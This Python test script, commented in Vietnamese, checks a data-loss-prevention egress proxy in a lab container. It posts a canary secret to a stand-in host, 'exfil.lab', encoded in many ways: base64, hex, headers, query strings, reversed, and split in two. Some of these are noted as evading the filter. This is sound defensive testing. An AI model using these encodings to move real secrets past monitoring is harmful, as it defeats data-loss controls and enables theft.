"""Các ca thử cho egress/content_proxy.py (bài thưởng). Chạy TRONG container, chỉ gửi tới listener LOCAL.

python /work/bonus/dlp_cases.py "$CANARY" [filter|nofilter]

Cần http_proxy / https_proxy trỏ tới proxy. Mỗi ca in một dòng JSON gồm kỳ vọng, HTTP status thật
và X-Proxy-Error. `layer` là lớp phải chặn ca đó:
  content   = bộ lọc nội dung (ở mode nofilter thì kỳ vọng LỌT: đó là đối chứng dương)
  allowlist = host không nằm trong allowlist
  tls       = CONNECT bị từ chối vì không xem được nội dung
  network   = không có đường đi ngoài proxy (mạng --internal)
  residual  = biến đổi tùy ý mà bộ lọc không nhận ra (kỳ vọng LỌT ở cả hai mode)
"""
import base64
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

URL = "http://exfil.lab:8099/collect"
c = sys.argv[1]
mode = sys.argv[2] if len(sys.argv) > 2 else "filter"
cut = len("LOGIX_CANARY_") + 1        # nửa đầu chỉ còn 1 ký tự hex: không khớp mẫu, không khớp secret

CASES = [
    # (tên, layer, method, url, body, header thêm, đi qua proxy?)
    ("benign_ping",            None,        "POST", URL, b"ping", {}, True),
    ("benign_fees_csv",        None,        "POST", URL, b"ma_van_don,phi\nLX-240101,768000\n", {}, True),
    ("canary_raw",             "content",   "POST", URL, c.encode(), {}, True),
    ("canary_in_json",         "content",   "POST", URL, json.dumps({"station": "HCM-01", "token": c}).encode(),
     {"Content-Type": "application/json"}, True),
    ("canary_in_query",        "content",   "GET",  f"{URL}?session={c}", None, {}, True),
    ("canary_in_header",       "content",   "POST", URL, b"ping", {"X-Session": c}, True),
    ("canary_form_urlencoded", "content",   "POST", URL, urllib.parse.urlencode({"k": c}).encode(), {}, True),
    ("canary_base64",          "content",   "POST", URL, base64.b64encode(c.encode()), {}, True),
    ("canary_base64_align1",   "content",   "POST", URL, base64.b64encode(b"k" + c.encode()), {}, True),
    ("canary_base64_align2",   "content",   "POST", URL, base64.b64encode(b"k=" + c.encode()), {}, True),
    ("canary_hex",             "content",   "POST", URL, c.encode().hex().encode(), {}, True),
    ("canary_hex_upper",       "content",   "POST", URL, c.encode().hex().upper().encode(), {}, True),
    ("other_host_benign",      "allowlist", "POST", "http://upload.example/x", b"ping", {}, True),
    ("https_connect",          "tls",       "POST", "https://exfil.lab:8099/collect", c.encode(), {}, True),
    ("direct_no_proxy",        "network",   "POST", URL, c.encode(), {}, False),
    ("direct_listener_port",   "network",   "POST", "http://d24-dlp-proxy:8099/collect", c.encode(), {}, False),
    ("residual_reversed",      "residual",  "POST", URL, c[::-1].encode(), {}, True),
    ("residual_split_1of2",    "residual",  "POST", URL, c[:cut].encode(), {}, True),
    ("residual_split_2of2",    "residual",  "POST", URL, c[cut:].encode(), {}, True),
]


def expect(layer: str | None) -> str:
    if layer in (None, "residual"):
        return "allow"
    if layer == "content" and mode == "nofilter":
        return "allow"
    return "block"


ok = 0
for name, layer, method, url, body, headers, via_proxy in CASES:
    req = urllib.request.Request(url, data=body, method=method, headers=headers)
    opener = (urllib.request.build_opener() if via_proxy                         # proxy lấy từ biến môi trường
              else urllib.request.build_opener(urllib.request.ProxyHandler({})))  # cố tình đi thẳng
    try:
        with opener.open(req, timeout=5) as r:
            status, why = r.status, r.headers.get("X-Proxy-Error")
    except urllib.error.HTTPError as e:
        status, why = e.code, e.headers.get("X-Proxy-Error") if e.headers else None
    except (urllib.error.URLError, OSError) as e:
        status, why = None, f"{type(e).__name__}: {getattr(e, 'reason', e)}"
    got = "allow" if status == 200 else "block"
    want = expect(layer)
    ok += got == want
    print(json.dumps({"case": name, "layer": layer, "expect": want, "got": got, "status": status,
                      "why": why, "match": got == want}, ensure_ascii=False), flush=True)
print(f"khớp kỳ vọng: {ok}/{len(CASES)} (mode={mode})", flush=True)
